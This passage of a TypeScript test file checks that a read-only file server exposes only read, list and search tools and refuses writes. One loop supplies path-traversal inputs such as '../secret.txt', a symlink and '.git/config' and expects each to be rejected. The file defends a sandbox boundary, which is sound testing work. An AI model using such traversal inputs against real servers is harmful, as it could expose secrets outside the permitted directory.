    const child = spawn(process.execPath, ["--experimental-strip-types", "--no-warnings", fileURLToPath(new URL("../runtime/apps/server/src/read-only-files.ts", import.meta.url)), root], { stdio: ["pipe", "pipe", "inherit"] });
    const lines = createInterface({ input: child.stdout })[Symbol.asyncIterator]();
    let id = 0;
    const ask = async (method: string, params: object) => {
      child.stdin.write(`${JSON.stringify({ jsonrpc: "2.0", id: ++id, method, params })}\n`);
      return JSON.parse((await lines.next()).value).result;
    };
    const call = async (name: string, input: object) => {
      const { content, isError = false } = await ask("tools/call", { name, arguments: input });
      return { text: content[0].text as string, isError };
    };
    try {
      const { tools } = await ask("tools/list", {});
      expect(tools.map((t: { name: string }) => t.name)).toEqual(["read_file", "list_files", "search_files"]);
      expect(tools.every((t: { annotations: { readOnlyHint: boolean } }) => t.annotations.readOnlyHint)).toBe(true);
      expect(await call("read_file", { path: "a.txt", offset: 2, limit: 1 })).toEqual({ text: "2\tTwo\n(1 more lines)", isError: false });
      expect((await call("list_files", {})).text).toBe("a.txt");
      expect((await call("search_files", { text: "two", ignore_case: true })).text).toBe("a.txt:2:Two");
      expect((await call("search_files", { text: "outside" })).text).toBe("No matches.");
      for (const path of ["../secret.txt", join(outside, "secret.txt"), "link", ".git/config", ".GIT/config", "missing", "."]) {
        const read = await call("read_file", { path });
        expect(read.isError, path).toBe(true);
        expect(read.text).not.toContain("outside words");
      }
      expect(await call("write_file", { path: "b.txt" })).toMatchObject({ isError: true });
    } finally {
      child.kill();
    }
  });
});
